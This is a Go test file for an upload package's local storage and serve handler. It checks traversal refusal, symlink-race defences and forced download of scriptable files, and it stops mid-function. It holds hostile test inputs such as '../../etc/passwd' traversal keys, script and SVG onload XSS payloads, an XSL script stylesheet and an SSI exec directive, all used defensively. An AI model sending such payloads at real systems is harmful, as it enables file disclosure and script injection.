package upload

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/textproto"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"testing/iotest"
	"unicode/utf8"

	"github.com/DonaldMurillo/gofastr/core/deploy"
	"github.com/DonaldMurillo/gofastr/core/deploy/deploytest"
	"github.com/DonaldMurillo/gofastr/internal/localseam"
	"github.com/DonaldMurillo/gofastr/internal/localstoragetest"
)

func readKey(t *testing.T, s *LocalStorage, key string) string {
	t.Helper()
	rc, err := s.Get(context.Background(), key)
	if err != nil {
		t.Fatal(err)
	}
	defer rc.Close()
	b, _ := io.ReadAll(rc)
	return string(b)
}

func mustSave(t *testing.T, s *LocalStorage, key, body string) {
	t.Helper()
	if err := s.Save(context.Background(), key, strings.NewReader(body)); err != nil {
		t.Fatalf("Save(%q): %v", key, err)
	}
}

func TestLocalStorageSaveAndGetRoundTrip(t *testing.T) {
	s := newTestLocalStorage(t, tmpDir(t))
	mustSave(t, s, "testfile.txt", "round trip test content")
	if got := readKey(t, s, "testfile.txt"); got != "round trip test content" {
		t.Fatalf("got %q", got)
	}
}

func TestLocalStorageDelete(t *testing.T) {
	s, ctx := newTestLocalStorage(t, tmpDir(t)), context.Background()
	mustSave(t, s, "deleteme.txt", "delete me")
	if ok, err := s.Exists(ctx, "deleteme.txt"); err != nil || !ok {
		t.Fatalf("before delete: %v %v", ok, err)
	}
	if err := s.Delete(ctx, "deleteme.txt"); err != nil {
		t.Fatal(err)
	}
	if ok, err := s.Exists(ctx, "deleteme.txt"); err != nil || ok {
		t.Fatalf("after delete: %v %v", ok, err)
	}
}

func TestLocalStorageRejectsPathTraversal(t *testing.T) {
	if newTestLocalStorage(t, tmpDir(t)).Save(context.Background(), "../../etc/passwd", strings.NewReader("evil")) == nil {
		t.Fatal("expected traversal error")
	}
}

func TestLocalStorageSubdirectoryCreation(t *testing.T) {
	s, ctx := newTestLocalStorage(t, tmpDir(t)), context.Background()
	mustSave(t, s, "sub/dir/file.txt", "nested")
	if rc, err := s.Get(ctx, "sub/dir/file.txt"); err != nil {
		t.Fatal(err)
	} else {
		rc.Close()
	}
	if ok, err := s.Exists(ctx, "sub/dir/file.txt"); err != nil || !ok {
		t.Fatalf("exists=%v err=%v", ok, err)
	}
}

func TestLocalStorageSaveAndExists(t *testing.T) {
	s, ctx := newTestLocalStorage(t, tmpDir(t)), context.Background()
	if ok, err := s.Exists(ctx, "nonexistent.txt"); err != nil || ok {
		t.Fatalf("missing=%v %v", ok, err)
	}
	mustSave(t, s, "exists.txt", "data")
	if ok, err := s.Exists(ctx, "exists.txt"); err != nil || !ok {
		t.Fatalf("exists=%v %v", ok, err)
	}
}

func TestLocalStorageDeployShape(t *testing.T) {
	deploytest.Run(t, NewLocalStorage(t.TempDir()), []deploytest.Case{
		{Shape: deploy.Shape{Replicas: 1, Disk: deploy.Persistent}, Want: nil},
		{Shape: deploy.Shape{Replicas: 3, Disk: deploy.Shared}, Want: nil},
		{Shape: deploy.Shape{Replicas: 3, Disk: deploy.Persistent}, Want: []string{deploytest.Refuse}},
		{Shape: deploy.Shape{Replicas: 3}, Want: []string{deploytest.Refuse}},
		{Shape: deploy.Shape{Replicas: 1, Disk: deploy.Ephemeral}, Want: []string{deploytest.Refuse}},
		{Shape: deploy.Shape{Replicas: 3, Disk: deploy.Ephemeral}, Want: []string{deploytest.Refuse, deploytest.Refuse}},
		{Shape: deploy.Shape{Replicas: 1, ScaleToZero: true}, Want: nil},
	})
}

func TestCanceledMutationsKeepObject(t *testing.T) {
	s := newTestLocalStorage(t, t.TempDir())
	mustSave(t, s, "a", "old")
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if s.Save(ctx, "a", strings.NewReader("new")) == nil || s.Delete(ctx, "a") == nil || readKey(t, s, "a") != "old" {
		t.Fatal("canceled mutation modified object")
	}
}

func TestCloseClosesThePinnedRoot(t *testing.T) {
	s := NewLocalStorage(t.TempDir())
	mustSave(t, s, "a", "x")
	pinned := s.root
	if pinned == nil {
		t.Fatal("Save pinned no root")
	}
	if err := s.Close(); err != nil {
		t.Fatal(err)
	}
	if _, err := pinned.Stat("."); err == nil {
		t.Fatal("pinned root still open")
	}
}

func TestFillStopsWhenStagingPermissionsFail(t *testing.T) {
	tmp, err := os.CreateTemp(t.TempDir(), "stage")
	if err != nil {
		t.Fatal(err)
	}
	_ = tmp.Close()
	r := strings.NewReader("upload")
	if err := new(LocalStorage).fill(tmp, r); err == nil || !strings.HasPrefix(err.Error(), "storage: restrict temp file:") || r.Len() != len("upload") {
		t.Fatalf("err=%v remaining=%d", err, r.Len())
	}
}

func localSuite() localstoragetest.Suite {
	return localstoragetest.Suite{
		NewStore: func(t testing.TB, base string) localstoragetest.Store { return newTestLocalStorage(t, base) },
		Tag:      "upload",
		RootNoun: "the storage root",
	}
}

func TestLocalStorageRefusesMidResolvePlant(t *testing.T) { localSuite().RefusesMidResolvePlant(t) }
func TestLocalStorageRunsTheSharedStore(t *testing.T)     { localSuite().RunsTheSharedStore(t) }
func TestLocalDeleteIsIdempotent(t *testing.T)            { localSuite().DeleteIsIdempotent(t) }
func TestLegacyKeysStayReachable(t *testing.T)            { localSuite().LegacyKeysStayReachable(t) }

func caseSensitiveTempDir(t *testing.T) string {
	t.Helper()
	base := t.TempDir()
	mustOK(t, os.WriteFile(filepath.Join(base, "probe-A"), nil, 0o600))
	if _, err := os.Stat(filepath.Join(base, "probe-a")); err == nil {
		t.Skip("filesystem folds case")
	}
	_ = os.Remove(filepath.Join(base, "probe-A"))
	return base
}

func countFoldListings(t *testing.T) *int {
	t.Helper()
	n := new(int)
	foldListHook = func(string) { *n++ }
	t.Cleanup(func() { foldListHook = nil })
	return n
}

func TestFoldWalkDoesNotListCaseSensitiveDirs(t *testing.T) {
	s, ctx := newTestLocalStorage(t, caseSensitiveTempDir(t)), context.Background()
	const key = "uploads/posts/avatar/photo_1_abc.png"
	mustSave(t, s, key, "x")
	mustSave(t, s, "uploads/posts/avatar/other_2_def.png", "x")
	listings := countFoldListings(t)
	for _, op := range []struct {
		name string
		run  func() error
	}{
		{"Get", func() error {
			rc, err := s.Get(ctx, key)
			if err == nil {
				_, _ = io.Copy(io.Discard, rc)
				rc.Close()
			}
			return err
		}},
		{"GetRange", func() error {
			rc, err := s.GetRange(ctx, key)
			if err == nil {
				rc.Close()
			}
			return err
		}},
		{"Exists", func() error { _, err := s.Exists(ctx, key); return err }},
		{"Save overwrite", func() error { return s.Save(ctx, key, strings.NewReader("y")) }},
		{"Delete", func() error { return s.Delete(ctx, key) }},
	} {
		*listings = 0
		if err := op.run(); err != nil || *listings != 0 {
			t.Errorf("%s: err=%v listings=%d", op.name, err, *listings)
		}
	}
}

func TestFoldWalkListsWhenTheSwappedSpellingIsTheSameFile(t *testing.T) {
	base := caseSensitiveTempDir(t)
	s := newTestLocalStorage(t, base)
	mustSave(t, s, "docs/report.txt", "x")
	if err := os.Link(filepath.Join(base, "docs", "report.txt"), filepath.Join(base, "docs", "REPORT.TXT")); err != nil {
		t.Skipf("hard links unavailable: %v", err)
	}
	listings := countFoldListings(t)
	rc, err := s.Get(context.Background(), "docs/report.txt")
	if err != nil {
		t.Fatal(err)
	}
	rc.Close()
	if *listings == 0 {
		t.Fatal("skipped listing on hard-linked case twin")
	}
}

func lstatFile(t *testing.T, base, name string) os.FileInfo {
	t.Helper()
	p := filepath.Join(base, name)
	if err := os.WriteFile(p, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	fi, err := os.Lstat(p)
	if err != nil {
		t.Fatal(err)
	}
	return fi
}

func TestDirMayFoldListsNormalizationCandidates(t *testing.T) {
	base := caseSensitiveTempDir(t)
	for _, name := range []string{"café.txt", "Key.png", "a;b.txt", "a`b.txt"} {
		if !dirMayFold(lstatFile(t, base, name), name, base, nil) {
			t.Errorf("dirMayFold(%q) = false", name)
		}
	}
	if dirMayFold(lstatFile(t, base, "123_456.png"), "123_456.png", base, nil) {
		t.Error("plain ASCII should not list")
	}
}

func TestDirMayFoldListsShortNamesAndWindows(t *testing.T) {
	base := caseSensitiveTempDir(t)
	for _, name := range []string{"PHOTO~1.PNG", "photo~1.png", "1~2"} {
		if !dirMayFold(lstatFile(t, base, name), name, base, nil) {
			t.Errorf("dirMayFold(%q) = false", name)
		}
	}
	plain := lstatFile(t, base, "123_456.png")
	if dirMayFold(plain, "123_456.png", base, nil) {
		t.Fatal("setup: plain ASCII listed")
	}
	foldGOOS = "windows"
	t.Cleanup(func() { foldGOOS = runtime.GOOS })
	if !dirMayFold(plain, "123_456.png", base, nil) {
		t.Error("Windows must always list")
	}
}

func swapBase(t *testing.T, swap func(t *testing.T, base string)) (*LocalStorage, string) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("Windows locks open folder")
	}
	dir, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	base := filepath.Join(dir, "uploads")
	store := newTestLocalStorage(t, base)
	mustSave(t, store, "old.txt", "old")
	swap(t, base)
	return store, base
}

func moveAway(t *testing.T, base string) {
	t.Helper()
	if err := os.Rename(base, base+".moved"); err != nil {
		t.Fatal(err)
	}
}

func replaceBase(t *testing.T, base string) {
	t.Helper()
	moveAway(t, base)
	if err := os.Mkdir(base, 0o700); err != nil {
		t.Fatal(err)
	}
}

func TestSaveFollowsAReplacedBase(t *testing.T) {
	for name, swap := range map[string]func(*testing.T, string){
		"moved away and replaced": replaceBase,
		"moved away":              moveAway,
		"deleted":                 func(t *testing.T, base string) { _ = os.RemoveAll(base) },
		"deleted and recreated":   func(t *testing.T, base string) { _ = errors.Join(os.RemoveAll(base), os.Mkdir(base, 0o700)) },
	} {
		t.Run(name, func(t *testing.T) {
			store, base := swapBase(t, swap)
			mustSave(t, store, "a/new.txt", "new")
			if got := readKey(t, newTestLocalStorage(t, base), "a/new.txt"); got != "new" {
				t.Fatalf("got %q", got)
			}
		})
	}
}

func TestReadsAndDeletesFollowAReplacedBase(t *testing.T) {
	ctx := context.Background()
	store, base := swapBase(t, replaceBase)
	mustOK(t, os.WriteFile(filepath.Join(base, "here.txt"), []byte("here"), 0o600))
	if ok, err := store.Exists(ctx, "here.txt"); err != nil || !ok {
		t.Errorf("Exists(here) = %v %v", ok, err)
	}
	if ok, err := store.Exists(ctx, "old.txt"); err != nil || ok {
		t.Errorf("Exists(old) = %v %v", ok, err)
	}
	if rc, err := store.Get(ctx, "here.txt"); err != nil {
		t.Errorf("Get(here): %v", err)
	} else {
		rc.Close()
	}
	if err := errors.Join(store.Delete(ctx, "here.txt"), store.Delete(ctx, "old.txt")); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(base, "here.txt")); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("here.txt survived")
	}
	if _, err := os.Stat(filepath.Join(base+".moved", "old.txt")); err != nil {
		t.Errorf("Delete reached moved folder")
	}
}

func TestReplacedBaseNeverFollowsAPlantedLink(t *testing.T) {
	store, base := swapBase(t, func(*testing.T, string) {})
	outside, planted := t.TempDir(), false
	localseam.AfterResolve = func(string) {
		if planted {
			return
		}
		planted = true
		moveAway(t, base)
		mustOK(t, os.Symlink(outside, base))
	}
	t.Cleanup(func() { localseam.AfterResolve = nil })
	_ = store.Save(context.Background(), "new.txt", strings.NewReader("ESCAPED"))
	if entries, err := os.ReadDir(outside); !planted || err != nil || len(entries) != 0 {
		t.Fatalf("planted=%v entries=%v err=%v", planted, entries, err)
	}
}

type onFirstRead struct {
	io.Reader
	swap func()
}

func (r *onFirstRead) Read(p []byte) (int, error) {
	if r.swap != nil {
		r.swap()
		r.swap = nil
	}
	return r.Reader.Read(p)
}

func TestSaveInProgressFollowsAReplacedBase(t *testing.T) {
	for name, swap := range map[string]func(*testing.T, string){"moved away and replaced": replaceBase, "moved away": moveAway} {
		t.Run(name, func(t *testing.T) {
			store, base := swapBase(t, func(*testing.T, string) {})
			body := &onFirstRead{Reader: strings.NewReader("new"), swap: func() { swap(t, base) }}
			if err := store.Save(context.Background(), "a/new.txt", body); err != nil {
				t.Fatal(err)
			}
			if got := readKey(t, newTestLocalStorage(t, base), "a/new.txt"); got != "new" {
				t.Fatalf("got %q", got)
			}
		})
	}
}

func TestReopenedBaseNeverFollowsAPlantedLink(t *testing.T) {
	store, base := swapBase(t, replaceBase)
	outside, planted := t.TempDir(), false
	localseam.BeforeReopen = func() {
		if planted {
			return
		}
		planted = true
		_ = errors.Join(os.Remove(base), os.Symlink(outside, base))
	}
	t.Cleanup(func() { localseam.BeforeReopen = nil })
	_ = store.Save(context.Background(), "new.txt", strings.NewReader("ESCAPED"))
	if entries, err := os.ReadDir(outside); !planted || err != nil || len(entries) != 0 {
		t.Fatalf("planted=%v entries=%v err=%v", planted, entries, err)
	}
}

func TestSweepSpilledPartRemovedAfterRefusal(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("TMPDIR", tmp)
	t.Setenv("TMP", tmp)
	t.Setenv("TEMP", tmp)
	if os.TempDir() != tmp {
		t.Fatalf("os.TempDir()=%q", os.TempDir())
	}
	body, ct := multipartBody(t, 2<<20)
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{MaxSize: 8 << 20, AllowedExts: []string{"png"}, Storage: &recordingStorage{}})(rec, req)
	if entries, _ := os.ReadDir(tmp); rec.Code != http.StatusBadRequest || len(entries) != 0 {
		t.Fatalf("code=%d spilled=%d", rec.Code, len(entries))
	}
}

func TestSweepSanitizeBoundsWork(t *testing.T) {
	huge := strings.Repeat("a.", 4<<20)
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	_ = SanitizeFilename(huge)
	runtime.ReadMemStats(&after)
	if got := after.TotalAlloc - before.TotalAlloc; got > 1<<20 {
		t.Fatalf("allocated %d bytes", got)
	}
}

func TestSweepMIMEAllowListIgnoresCase(t *testing.T) {
	if err := ValidateMIME(bytes.NewReader([]byte("plain text")), []string{"Text/Plain"}); err != nil {
		t.Fatal(err)
	}
}

func TestSweepSanitizeStripsC1Controls(t *testing.T) {
	if got := SanitizeFilename("a\u009b31mb\u0090.txt"); strings.ContainsAny(got, "\u009b\u0090") {
		t.Fatalf("kept C1: %q", got)
	}
}

func TestSweepResolveRefusesSymlinkedMissingTail(t *testing.T) {
	base, outside := t.TempDir(), t.TempDir()
	if err := os.Symlink(outside, base+"/link"); err != nil {
		t.Skip("symlinks unavailable:", err)
	}
	if _, _, err := ResolveUnderRoot(base, base+"/link/new/file.txt"); !errors.Is(err, ErrInvalidKey) {
		t.Fatalf("err=%v", err)
	}
}

type cancelAtEOF struct {
	r      *strings.Reader
	cancel func()
}

func (c *cancelAtEOF) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	if err != nil {
		c.cancel()
	}
	return n, err
}

func TestSweepSaveCanceledAfterCopyKeepsObject(t *testing.T) {
	ls := newTestLocalStorage(t, t.TempDir())
	mustSave(t, ls, "k.txt", "old")
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	if err := ls.Save(ctx, "k.txt", &cancelAtEOF{r: strings.NewReader("new"), cancel: cancel}); !errors.Is(err, context.Canceled) || readKey(t, ls, "k.txt") != "old" {
		t.Fatalf("canceled save failed: %v", err)
	}
}

func TestSweepFoldWalkErrorNamesNoRoot(t *testing.T) {
	base := t.TempDir()
	mustOK(t, os.WriteFile(base+"/file.txt", []byte("x"), 0o600))
	err := RefuseFoldedKey("file.txt/child", "", base, nil)
	if err == nil {
		if runtime.GOOS == "windows" {
			t.Skip("Windows reports missing")
		}
		t.Fatal("expected error")
	}
	if strings.Contains(err.Error(), base) {
		t.Fatalf("leaked root: %v", err)
	}
}

func mountServe(t *testing.T, storage Storage) http.Handler {
	t.Helper()
	mux := http.NewServeMux()
	mux.HandleFunc("/uploads/{key...}", ServeHandler(storage))
	return mux
}

func saveKey(t *testing.T, storage Storage, key, content string) {
	t.Helper()
	if err := storage.Save(context.Background(), key, strings.NewReader(content)); err != nil {
		t.Fatalf("Save(%q): %v", key, err)
	}
}

type truncatedStorage struct {
	nopStorage
	data string
}

func (s truncatedStorage) Get(context.Context, string) (io.ReadCloser, error) {
	return io.NopCloser(io.MultiReader(strings.NewReader(s.data), iotest.ErrReader(io.ErrUnexpectedEOF))), nil
}

type nonSeekableStorage struct{ data string }

func (n nonSeekableStorage) Save(context.Context, string, io.Reader) error { return nil }
func (n nonSeekableStorage) Delete(context.Context, string) error          { return nil }
func (n nonSeekableStorage) Exists(context.Context, string) (bool, error)  { return true, nil }
func (n nonSeekableStorage) Get(context.Context, string) (io.ReadCloser, error) {
	return io.NopCloser(strings.NewReader(n.data)), nil
}

func localServeHandler(t *testing.T) (http.Handler, string) {
	t.Helper()
	dir := t.TempDir()
	body := strings.Repeat("abcdefghij", 10)
	if err := os.WriteFile(filepath.Join(dir, "big.bin"), []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	return ServeHandler(newTestLocalStorage(t, dir)), body
}

func TestServeHandlerTruncatedStream(t *testing.T) {
	t.Run("during sniff", func(t *testing.T) {
		rec := httptest.NewRecorder()
		mountServe(t, truncatedStorage{data: "partial"}).ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/uploads/file", nil))
		if rec.Code != http.StatusInternalServerError {
			t.Fatalf("status=%d", rec.Code)
		}
	})
	t.Run("after headers", func(t *testing.T) {
		rec, data := httptest.NewRecorder(), strings.Repeat("a", 1024)
		defer func() {
			if v := recover(); v != http.ErrAbortHandler || rec.Body.String() != data {
				t.Fatalf("recover=%v len=%d", v, rec.Body.Len())
			}
		}()
		mountServe(t, truncatedStorage{data: data}).ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/uploads/file", nil))
	})
}

func TestServeHandlerBlocksTraversal(t *testing.T) {
	t.Parallel()
	root := t.TempDir()
	baseDir, secretDir := filepath.Join(root, "uploads"), filepath.Join(root, "secrets")
	mustOK(t, os.MkdirAll(baseDir, 0o750))
	mustOK(t, os.MkdirAll(secretDir, 0o750))
	secret := "TRAVERSAL_SECRET_" + filepath.Base(root)
	mustOK(t, os.WriteFile(filepath.Join(secretDir, "secret.txt"), []byte(secret), 0o600))
	storage := newTestLocalStorage(t, baseDir)
	saveKey(t, storage, "users/avatar/a.png", "png-body")
	for _, key := range []string{"../secrets/secret.txt", "..\\secrets\\secret.txt", "..%2f..%2fsecrets/secret.txt", "/etc/passwd"} {
		req := httptest.NewRequest(http.MethodGet, "/uploads/x", nil)
		req.SetPathValue("key", key)
		rr := httptest.NewRecorder()
		ServeHandler(storage).ServeHTTP(rr, req)
		if rr.Code < 400 || rr.Code >= 500 || strings.Contains(rr.Body.String(), secret) {
			t.Errorf("key=%q status=%d", key, rr.Code)
		}
	}
}

func TestServeHandlerMissingKey404(t *testing.T) {
	t.Parallel()
	rr := httptest.NewRecorder()
	mountServe(t, newTestLocalStorage(t, t.TempDir())).ServeHTTP(rr, httptest.NewRequest(http.MethodGet, "/uploads/does-not-exist.png", nil))
	if rr.Code != http.StatusNotFound || strings.Contains(rr.Body.String(), t.TempDir()) {
		t.Fatalf("status=%d body=%q", rr.Code, rr.Body.String())
	}
}

func TestServeHandlerSniffsContentType(t *testing.T) {
	t.Parallel()
	storage := newTestLocalStorage(t, t.TempDir())
	saveKey(t, storage, "img/a.png", "\x89PNG\r\n\x1a\n"+strings.Repeat("\x00", 64))
	rr := httptest.NewRecorder()
	mountServe(t, storage).ServeHTTP(rr, httptest.NewRequest(http.MethodGet, "/uploads/img/a.png", nil))
	if rr.Code != http.StatusOK || !strings.HasPrefix(rr.Header().Get("Content-Type"), "image/png") ||
		rr.Header().Get("X-Content-Type-Options") != "nosniff" || !bytes.Contains(rr.Body.Bytes(), []byte("\x89PNG")) {
		t.Fatalf("unexpected response: %d %v", rr.Code, rr.Header())
	}
}

func TestServeHandlerNeutralizesHTML(t *testing.T) {
	t.Parallel()
	storage := newTestLocalStorage(t, t.TempDir())
	saveKey(t, storage, "evil.html", "<html><body><script>alert('xss')</script></body></html>")
	saveKey(t, storage, "evil.svg", `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`)
	h := mountServe(t, storage)
	for _, p := range []string{"/uploads/evil.html", "/uploads/evil.svg"} {
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, httptest.NewRequest(http.MethodGet, p, nil))
		if rr.Code != http.StatusOK || rr.Header().Get("Content-Type") != "application/octet-stream" || !strings.HasPrefix(rr.Header().Get("Content-Disposition"), "attachment") {
			t.Errorf("%s: %d %v", p, rr.Code, rr.Header())
		}
	}
}

func TestServeHandlerMethodNotAllowed(t *testing.T) {
	t.Parallel()
	h := ServeHandler(newTestLocalStorage(t, t.TempDir()))
	for _, method := range []string{http.MethodPost, http.MethodPut, http.MethodDelete, http.MethodPatch} {
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, httptest.NewRequest(method, "/uploads/x", nil))
		if rr.Code != http.StatusMethodNotAllowed || rr.Header().Get("Allow") != "GET, HEAD" {
			t.Errorf("%s: %d Allow=%q", method, rr.Code, rr.Header().Get("Allow"))
		}
	}
}

func TestServeHandlerAnswersRangeRequest(t *testing.T) {
	h, body := localServeHandler(t)
	req := httptest.NewRequest("GET", "/big.bin", nil)
	req.Header.Set("Range", "bytes=10-19")
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusPartialContent || rec.Body.String() != body[10:20] || rec.Header().Get("Content-Range") != "bytes 10-19/"+strconv.Itoa(len(body)) {
		t.Fatalf("status=%d body=%q cr=%q", rec.Code, rec.Body.String(), rec.Header().Get("Content-Range"))
	}
}

func TestServeHandlerAdvertisesAcceptRanges(t *testing.T) {
	h, _ := localServeHandler(t)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, httptest.NewRequest("GET", "/big.bin", nil))
	if rec.Header().Get("Accept-Ranges") != "bytes" {
		t.Errorf("Accept-Ranges=%q", rec.Header().Get("Accept-Ranges"))
	}
}

func TestRangeServingKeepsScriptableGuard(t *testing.T) {
	dir := t.TempDir()
	mustOK(t, os.WriteFile(filepath.Join(dir, "x.svg"), []byte("<svg onload=alert(1)>"), 0o600))
	rec := httptest.NewRecorder()
	ServeHandler(newTestLocalStorage(t, dir)).ServeHTTP(rec, httptest.NewRequest("GET", "/x.svg", nil))
	if rec.Header().Get("Content-Type") != "application/octet-stream" || rec.Header().Get("Content-Disposition") != "attachment" || rec.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("headers=%v", rec.Header())
	}
}

func TestServeHandlerFallsBackWithoutRangeGetter(t *testing.T) {
	req := httptest.NewRequest("GET", "/k", nil)
	req.Header.Set("Range", "bytes=0-3")
	rec := httptest.NewRecorder()
	ServeHandler(nonSeekableStorage{data: "hello world"}).ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || rec.Body.String() != "hello world" {
		t.Fatalf("status=%d body=%q", rec.Code, rec.Body.String())
	}
}

func TestLocalStorageImplementsRangeGetter(t *testing.T) {
	dir := t.TempDir()
	mustOK(t, os.WriteFile(filepath.Join(dir, "f.bin"), []byte("0123456789"), 0o600))
	var s Storage = newTestLocalStorage(t, dir)
	rg, ok := s.(RangeGetter)
	if !ok {
		t.Fatal("missing RangeGetter")
	}
	rs, err := rg.GetRange(context.Background(), "f.bin")
	if err != nil {
		t.Fatal(err)
	}
	defer rs.Close()
	_, _ = rs.Seek(4, io.SeekStart)
	if got, _ := io.ReadAll(rs); string(got) != "456789" {
		t.Errorf("got %q", got)
	}
}

func TestGetRangeRejectsTraversal(t *testing.T) {
	if _, err := newTestLocalStorage(t, t.TempDir()).GetRange(context.Background(), "../../etc/passwd"); err == nil {
		t.Fatal("accepted traversal")
	}
}

func TestServeGuard_XMLNeutralization(t *testing.T) {
	t.Parallel()
	storage := newTestLocalStorage(t, t.TempDir())
	cases := []struct{ name, key, body string }{
		{"xml document with stylesheet PI", "report.xml", `<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="style.xsl"?><root/>`},
		{"xsl stylesheet emitting script", "style.xsl", `<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html><body><script>alert(1)</script></body></html></xsl:template></xsl:stylesheet>`},
		{"xml body behind benign extension", "notes.txt", `<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="style.xsl"?><root/>`},
	}
	for _, tc := range cases {
		saveKey(t, storage, tc.key, tc.body)
	}
	h := mountServe(t, storage)
	for _, tc := range cases {
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, httptest.NewRequest(http.MethodGet, "/uploads/"+tc.key, nil))
		if rr.Code != http.StatusOK || rr.Header().Get("Content-Type") != "application/octet-stream" || !strings.HasPrefix(rr.Header().Get("Content-Disposition"), "attachment") {
			t.Errorf("%s: %d %v", tc.key, rr.Code, rr.Header())
		}
	}
}

func TestServeGuard_ExtCaseFolding(t *testing.T) {
	t.Parallel()
	for _, e := range []string{"HTML", "HTM", "XHTML", "SVG", "Svg"} {
		if ext("payload."+e) != strings.ToLower(e) || !scriptableExt("payload."+e) {
			t.Errorf("ext/scriptableExt failed for %s", e)
		}
	}
}

func TestServeGuardAppliesToHeadRequests(t *testing.T) {
	t.Parallel()
	local := newTestLocalStorage(t, t.TempDir())
	saveKey(t, local, "x.svg", "<svg onload=alert(1)>")
	saveKey(t, local, "y.html", "<html><script>alert(2)</script></html>")
	for _, sc := range []struct {
		name    string
		storage Storage
		key     string
	}{
		{"get path, sniff leg", nonSeekableStorage{data: "<html><script>alert(1)</script></html>"}, "y.html"},
		{"range path, sniff leg", local, "y.html"},
		{"range path, ext leg", local, "x.svg"},
	} {
		t.Run(sc.name, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodHead, "/uploads/"+sc.key, nil)
			req.SetPathValue("key", sc.key)
			rec := httptest.NewRecorder()
			ServeHandler(sc.storage).ServeHTTP(rec, req)
			if rec.Code != http.StatusOK || rec.Header().Get("Content-Type") != "application/octet-stream" ||
				rec.Header().Get("Content-Disposition") != "attachment" || rec.Header().Get("X-Content-Type-Options") != "nosniff" || rec.Body.Len() != 0 {
				t.Fatalf("HEAD failed: %d len=%d hdr=%v", rec.Code, rec.Body.Len(), rec.Header())
			}
		})
	}
}

func assertServeDisposition(t *testing.T, store Storage, method, key string, wantAtt bool) {
	t.Helper()
	req := httptest.NewRequest(method, "/uploads/"+key, nil)
	req.SetPathValue("key", key)
	rec := httptest.NewRecorder()
	ServeHandler(store).ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status=%d", rec.Code)
	}
	ct, cd := rec.Header().Get("Content-Type"), rec.Header().Get("Content-Disposition")
	if wantAtt {
		if ct != "application/octet-stream" || !strings.HasPrefix(cd, "attachment") {
			t.Errorf("ct=%q cd=%q", ct, cd)
		}
		return
	}
	if !strings.HasPrefix(ct, "image/png") || cd != "" {
		t.Errorf("happy PNG ct=%q cd=%q", ct, cd)
	}
}

func TestServeForcesDownloadDangerous(t *testing.T) {
	t.Parallel()
	cases := []struct {
		name, key, body  string
		wantAtt, localOK bool
	}{
		{"happy png inline", "photo.png", "\x89PNG\r\n\x1a\n" + strings.Repeat("\x00", 32), false, true},
		{"svg body behind png ext", "avatar.png", `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>`, true, true},
		{"zip archive", "bundle.zip", "PK\x03\x04" + strings.Repeat("\x00", 32), true, true},
		{"gzipped svg", "icon.svgz", "\x1f\x8b\x08\x00" + strings.Repeat("\x00", 32), true, true},
		{"executable extension", "script.js", "alert(document.domain);", true, true},
		{"pe binary behind bin ext", "tool.bin", "MZ\x90\x00\x03\x00\x00\x00\x04\x00", true, true},
		{"shtml extension", "page.shtml", "<!--#exec cmd=\"id\"-->", true, true},
		{"legacy trailing dot svg", "legacy.svg.", "<svg/>", true, false},
	}
	local := newTestLocalStorage(t, t.TempDir())
	for _, tc := range cases {
		if tc.localOK {
			saveKey(t, local, tc.key, tc.body)
		}
	}
	for _, tc := range cases {
		for _, method := range []string{http.MethodGet, http.MethodHead} {
			t.Run(tc.name+"/"+method+"/stream", func(t *testing.T) {
				assertServeDisposition(t, nonSeekableStorage{data: tc.body}, method, tc.key, tc.wantAtt)
			})
			if tc.localOK {
				t.Run(tc.name+"/"+method+"/range", func(t *testing.T) {
					assertServeDisposition(t, local, method, tc.key, tc.wantAtt)
				})
			}
		}
	}
}

func newTestLocalStorage(t testing.TB, base string) *LocalStorage {
	t.Helper()
	store := NewLocalStorage(base)
	t.Cleanup(func() {
		if err := store.Close(); err != nil {
			t.Errorf("close upload storage: %v", err)
		}
	})
	return store
}

func tmpDir(t *testing.T) string {
	t.Helper()
	return t.TempDir()
}

func newMultipartBody(t *testing.T, filename, content string) (*bytes.Buffer, string) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	part, err := w.CreateFormFile("file", filename)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = part.Write([]byte(content))
	_ = w.Close()
	return &buf, w.FormDataContentType()
}

func multipartBody(t *testing.T, fileSize int) (*bytes.Buffer, string) {
	t.Helper()
	return newMultipartBody(t, "big.bin", strings.Repeat("A", fileSize))
}

func multipartBodyWithPartContentType(t *testing.T, filename, partCT string, content []byte) (*bytes.Buffer, string) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	hdr := textproto.MIMEHeader{}
	hdr.Set("Content-Disposition", `form-data; name="file"; filename="`+filename+`"`)
	hdr.Set("Content-Type", partCT)
	part, err := w.CreatePart(hdr)
	if err != nil {
